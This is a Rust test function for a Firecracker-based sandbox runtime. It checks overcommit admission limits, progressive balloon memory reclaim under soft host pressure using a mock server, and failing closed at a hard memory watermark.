fn overcommit_admission_balloon_reclaim_and_oom_guard_oracle() {
    use mabox_node::{BalloonConfig, HostMemoryInfo, OvercommitConfig};

    let root = unique_temp_dir("wave5-overcommit-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let rootfs = root.join("base.ext4");
    let kernel = root.join("vmlinux");
    fs::write(&rootfs, b"overcommit-rootfs").expect("write rootfs");
    fs::write(&kernel, b"overcommit-kernel").expect("write kernel");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.overcommit = OvercommitConfig {
        cpu_ratio: 4.0,
        memory_ratio: 2.0,
        host_memory_reserve_mib: 512,
        max_host_memory_utilization_pct: 85,
        balloon_reclaim_threshold_pct: 75,
        max_allocated_cpu: 4,
        max_allocated_memory_mib: 1024,
    };
    config.balloon = Some(BalloonConfig {
        amount_mib: 64,
        deflate_on_oom: true,
        stats_polling_interval_s: 0,
        free_page_reporting: Some(true),
    });

    let healthy_host = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 10_000,
    };
    assert_eq!(
        config
            .overcommit
            .effective_advertised_capacity(4, Some(healthy_host)),
        (16, (16_384 - 512) * 2)
    );
    let pressured_host = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 2_000,
    };
    assert_eq!(
        config
            .overcommit
            .effective_advertised_capacity(4, Some(pressured_host)),
        (0, 0)
    );

    let mut runtime = FirecrackerRuntime::new(config);
    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 2,
        memory_mib: 512,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    let id = SandboxId::new("overcommit-vm-1").expect("valid id");
    let sandbox_dir = root.join("state/sandboxes/overcommit-vm-1");
    let sock_path = sandbox_dir.join("firecracker.sock");
    let pid_path = sandbox_dir.join("firecracker.pid");
    let (fc_srv, fc_rx) = spawn_mock_fc_server(sock_path, pid_path, "PATCH /balloon ");

    runtime
        .launch_with_policy(&id, &spec, &SandboxPolicy::default())
        .expect("initial launch within overcommit ceiling should succeed");
    assert_eq!(runtime.allocated_capacity(), (2, 512));

    let too_many_cpus = SandboxSpec {
        vcpu_count: 4,
        memory_mib: 256,
        ..spec.clone()
    };
    let cpu_err = runtime
        .check_overcommit_admission(Some(&too_many_cpus), Some(healthy_host))
        .expect_err("exceeding max_allocated_cpu must fail closed");
    assert!(matches!(
        cpu_err,
        FirecrackerRuntimeError::CapacityExceeded {
            resource: "cpu",
            ..
        }
    ));

    let soft_pressure = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 3_600,
    };
    runtime
        .check_overcommit_admission(Some(&spec), Some(soft_pressure))
        .expect("soft pressure below hard watermark should trigger balloon reclaim and admit");
    fc_srv
        .join()
        .expect("mock fc server should receive PATCH /balloon");
    let captured = fc_rx.recv().expect("captured fc requests");
    let balloon_patch = captured
        .iter()
        .find(|(line, _)| line.starts_with("PATCH /balloon "))
        .expect("expected live PATCH /balloon inflation request under soft pressure");
    let new_target = balloon_patch.1["amount_mib"]
        .as_u64()
        .expect("numeric balloon amount_mib");
    assert!(
        new_target > 64 && new_target <= 256,
        "balloon should inflate progressively from 64 MiB toward <= 50% guest RAM, got {new_target}"
    );

    let oom_err = runtime
        .check_overcommit_admission(Some(&spec), Some(pressured_host))
        .expect_err("hard physical RAM watermark must fail closed to protect host from OOM");
    assert!(matches!(
        oom_err,
        FirecrackerRuntimeError::HostMemoryPressure {
            used_pct: 87,
            max_pct: 85,
            ..
        }
    ));

    runtime.destroy(&id).expect("destroy overcommit sandbox");
    assert_eq!(runtime.allocated_capacity(), (0, 0));
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}
